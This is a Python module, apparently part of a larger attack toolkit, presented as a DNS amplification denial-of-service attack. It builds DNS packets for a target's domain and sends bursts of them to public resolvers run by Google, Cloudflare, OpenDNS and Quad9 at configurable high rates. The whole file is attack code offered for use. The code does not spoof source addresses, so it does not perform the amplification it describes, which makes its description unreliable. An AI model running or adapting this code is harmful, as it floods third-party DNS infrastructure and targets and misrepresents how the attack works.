#!/usr/bin/env python3
"""
DNS Amplification Attack Module
Uses DNS servers to amplify attack traffic
"""

import time
import random
import socket
import struct
from typing import Dict, Any
from .base_attack import BaseAttack

class DNSAmplificationAttack(BaseAttack):
    """DNS Amplification Attack Implementation"""
    
    def __init__(self):
        super().__init__()
        self.dns_servers = [
            '8.8.8.8', '8.8.4.4',  # Google DNS
            '1.1.1.1', '1.0.0.1',  # Cloudflare DNS
            '208.67.222.222', '208.67.220.220',  # OpenDNS
            '9.9.9.9', '149.112.112.112'  # Quad9 DNS
        ]
    
    def get_name(self) -> str:
        return "DNS Amplification Attack"
    
    def get_description(self) -> str:
        return "Uses DNS servers to amplify attack traffic against the target"
    
    def get_parameters(self) -> Dict[str, Any]:
        return {
            'query_count': {
                'type': 'int',
                'default': 1000,
                'min': 100,
                'max': 10000,
                'description': 'Number of DNS queries to send'
            },
            'query_rate': {
                'type': 'int',
                'default': 100,
                'min': 10,
                'max': 1000,
                'description': 'Queries per second'
            },
            'query_type': {
                'type': 'select',
                'options': ['A', 'AAAA', 'ANY', 'TXT'],
                'default': 'ANY',
                'description': 'DNS query type'
            }
        }
    
    def _execute_attack(self) -> None:
        """Execute DNS amplification attack"""
        try:
            # Get parameters
            query_count = self.params.get('query_count', 1000)
            query_rate = self.params.get('query_rate', 100)
            query_type = self.params.get('query_type', 'ANY')
            
            # Calculate delay between queries
            delay = 1.0 / query_rate if query_rate > 0 else 0.01
            
            # Create UDP socket
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.settimeout(5)
            
            try:
                # Create and send DNS queries
                for i in range(query_count):
                    if not self.is_running:
                        break
                    
                    # Select random DNS server
                    dns_server = random.choice(self.dns_servers)
                    
                    # Create DNS query
                    query = self._create_dns_query(query_type)
                    
                    # Send query to DNS server
                    sock.sendto(query, (dns_server, 53))
                    
                    # Update statistics
                    self._update_stats(packets=1, bytes=len(query))
                    
                    # Add delay
                    if delay > 0:
                        time.sleep(delay)
                        
            finally:
                sock.close()
                
        except Exception as e:
            self._add_error(f"DNS amplification execution error: {str(e)}")
    
    def _create_dns_query(self, query_type: str) -> bytes:
        """Create DNS query packet"""
        # DNS header
        transaction_id = random.randint(1, 65535)
        flags = 0x0100  # Standard query
        questions = 1
        answers = 0
        authority = 0
        additional = 0
        
        header = struct.pack('!HHHHHH',
            transaction_id, flags, questions, answers, authority, additional
        )
        
        # Query section
        domain = self.target['host']
        query_name = b''
        for part in domain.split('.'):
            query_name += struct.pack('B', len(part)) + part.encode()
        query_name += b'\x00'  # End of name
        
        # Query type and class
        if query_type == 'A':
            qtype = 1
        elif query_type == 'AAAA':
            qtype = 28
        elif query_type == 'ANY':
            qtype = 255
        elif query_type == 'TXT':
            qtype = 16
        else:
            qtype = 1
        
        qclass = 1  # IN (Internet)
        
        query_section = query_name + struct.pack('!HH', qtype, qclass)
        
        # Combine header and query
        packet = header + query_section
        
        return packet
